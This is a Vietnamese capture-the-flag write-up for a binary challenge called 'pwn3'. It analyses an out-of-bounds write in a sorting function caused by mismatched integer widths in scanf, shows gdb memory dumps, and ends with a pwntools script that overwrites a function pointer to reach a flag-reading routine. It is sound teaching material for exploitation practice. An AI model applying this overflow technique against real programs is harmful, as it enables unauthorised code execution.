# [CTF] - [pwn3]

> **Meta Info**
> - **Author:** Hoan (KMA)
> - **Difficulty:** Easy


---

## PHẦN 1: PHÂN TÍCH BÀI (Challenge Analysis)

### 1. Thông tin chung & Checksec
- **File nhận được:** `pwn3 pwn3.c  `  
- **Kết quả checksec:**
  ```bash
      Arch:     amd64-64-little
      RELRO:    Full RELRO
      Stack:    Canary found
      NX:       NX enabled
      PIE:      PIE enabled

### 2. Phân tích tĩnh :
- Chương trình tạo 1 `struct robot` với các hàm gọi tương ứng :
```
void InitRobot(struct Robot *robot) {
    robot->speak = speak;
    robot->say_hello = say_hello;
    robot->cat_flag = cat_flag;
    robot->cook = cook;
    robot->emergency = emergency;
    robot->addition = addition; 
    robot->subtraction = subtraction;
    robot->division = division;
    robot->multiplication = multiplication;
    robot->simple_sorted = simple_sorted;
}
```
- Có cả `cat_flag` , khả năng là ta phải lấy `shell` bằng cách này . 
- Nhưng khi vô `menu` chương trình chỉ cho chạy từ `addition` trở xuống 
- Điều ta nên để ý là chỉ mỗi hàm `simple_sorted` , nhìn qua nó là 1 hàm xếp với cơ chế xếp từ bé tới lớn , nhưng điểm đáng lưu ý là nó tạo mảng `sort[100]` trước `struct robut` , có thể dùng gì đó để `overrite` :
```
unsigned long i,j;
unsigned long temp;
long long sort[100]; 
#define MAXSORTSIZE 100
void simple_sorted()
{   
    unsigned long n_sort_number;
    puts("How many numbers do you want to sort? ");
    scanf("%u", (unsigned int *)&n_sort_number);

    if (*(unsigned int*)&n_sort_number <= MAXSORTSIZE) {
        for (i = 0; i < n_sort_number; i++) {
            printf("Enter the element: ");
            scanf("%lld", &sort[i]);  
            if(sort[i] < 0)
            {
                puts("Unable to process negative for now!!!");
                n_sort_number = i;
                break;
            }
        }

        // Bubble sort algorithm
        for (i = 0; i < n_sort_number - 1; i++) {
            for (j = 0; j < n_sort_number - i - 1; j++) {
                if (sort[j] > sort[j + 1]) {
                    // Swap elements
                    temp = sort[j];
                    sort[j] = sort[j + 1];
                    sort[j + 1] = temp;
                }
            }
        }

        printf("\nSorted array: "); 
        for (i = 0; i < n_sort_number; i++) {
            printf("%llu\n", sort[i]);
        }
        printf("\n");
    } else {
        printf("Number of elements exceeds the maximum size.\n");
    }
}
```

## PHẦN 2: HƯỚNG VÀ CÁCH GIẢI :
---
### 1. Ý tưởng :
- Khi ở `gdb` nếu để ý ta có thể thấy cả 2 biến `i` của `menu` và `n_sort_number` khi chạy đầu lấy là `rbp - 0x10` , sau nhiều lần thử thì có thể kết luận rằng 2 biến đó cùng 1 địa chỉ .
- Đầu tiên , ở phần nhập `i` ở menu chương trình lấy kiểu `%ld` nghĩa là lấy `8byte` để ghi vào `i` nhưng `return int` nên `choice` chỉ đọc `4byte` thấp . 
- Còn khi qua `n_sort_number` khai kiểu `unsigned long (8byte)` nhưng `scanf` kiểu `%u (4byte)` nhưng khi lặp phần tử để ghi dữ liệu thì lại là `unsigned long (8byte)`
```
for (i = 0; i < n_sort_number; i++) { <--- ở đây 
        printf("Enter the element: ");
        scanf("%lld", &sort[i]);  
        (sort[i] < 0)
```
- Nghĩa là ta có thể đánh lừa chương trình cho nhập nhiều hơn `100` phần tử mà nó đã giới hạn . 
- Cách làm : ở lần đầu nhập vì `i` khai báo `8` mà chỉ đọc `4` => ghi `4 byte` cao là số cực lớn , `4 byte` thấp thì hợp lệ , ví dụ dãy `0x1231231200000005` -->`i` trả về `0x5`
. Sau đó khi qua nhập `n_sort_number` ta nhập giá trị bất kì vì dù sao `4 byte` cao đã được dữ nguyên chỉ ghi vào `4 byte` thấp , dữ liệu sẽ có dạng `0x0x12312312XXXXXXXX` , sau đó nó chỉ so sánh `4byte` đó với 100 và bê nguyên đống đó để làm điều kiện vòng lặp --> lặp rất nhiều hay nói cách khác có thể ghi đè dữ liệu ra ngoài mảng `sort` 100 phần tử 
- Dùng gdb để xem dưới `sort` là gì :
```
x555555558390 <sort+784>:      0x0000000000000000      0x0000000000000000
0x5555555583a0 <robot>: 0x0000555555555722      0x000055555555573c
0x5555555583b0 <robot+16>:      0x0000555555555756      0x0000555555555770
0x5555555583c0 <robot+32>:      0x000055555555578a      0x0000555555555663
0x5555555583d0 <robot+48>:      0x00005555555557a4      0x0000555555555863
pwndbg>
0x5555555583e0 <robot+64>:      0x0000555555555924      0x000055555555537c
```
- Dưới đó chính là `robot` với thứ tự lần lượt là `speak -> say_hello -> cat_flag` nếu tính vậy thì `cat_flag` sẽ là phần tử thứ `103` , điều ta đang muốn thực hiện sẽ là ghi đè dữ liệu của địa chỉ `cat_flag` vô 1 trong các hàm được gọi trong `menu` , ta sẽ chọn `addition` là phần tử thứ `106` 
- Rồi sao để dừng nó lại khi đúng `106` , trong hàm có cơ chế khi nhập số âm hoặc không hợp lệ nó sẽ thoát hàm , ta chỉ cần nhập số âm vào phần tử `107`
- Ta tận dụng cơ chế sắp xếp , nó sẽ đẩy hết giá trị nhỏ lên trước , ta chỉ cần gửi toàn dữ liệu 0 vô là có thể thành công đẩy `cat_flag` xuống đó 
- Nhưng cách nào để ghì đè hết `106` phần tử mà không đi qua `102` ? Khi đến `102` ta sẽ dùng chiêu cũ , nhập `+` để nó bỏ qua mà không ghì đè từ đó có thể thành công 

### 2. Kịch bản khai thác :
```
#!/usr/bin/env python3
from pwn import *

exe = ELF("./pwn3", checksec=False)
context.binary = exe

p = process(exe.path)

gdb.attach(p, gdbscript='''
    b *menu+249
    b *simple_sorted+69
    b *menu+197
    c
''')
###ovr : n_sort_number 
p.sendlineafter(b'choice: \n',str(0x1231231200000005).encode())
p.sendlineafter(b'sort? ',str(0x1231231200000002).encode())


###ovr : addition
for i in range (102) :
    p.sendlineafter(b'Enter the element: ',b'0')

p.sendlineafter(b'Enter the element: ',b'+')

for i in range (3) :
    p.sendlineafter(b'Enter the element: ',b'0')
p.sendlineafter(b'Enter the element: ',b'-1')

###get_shell :
p.sendlineafter(b'choice: \n',b'1')

p.interactive()
```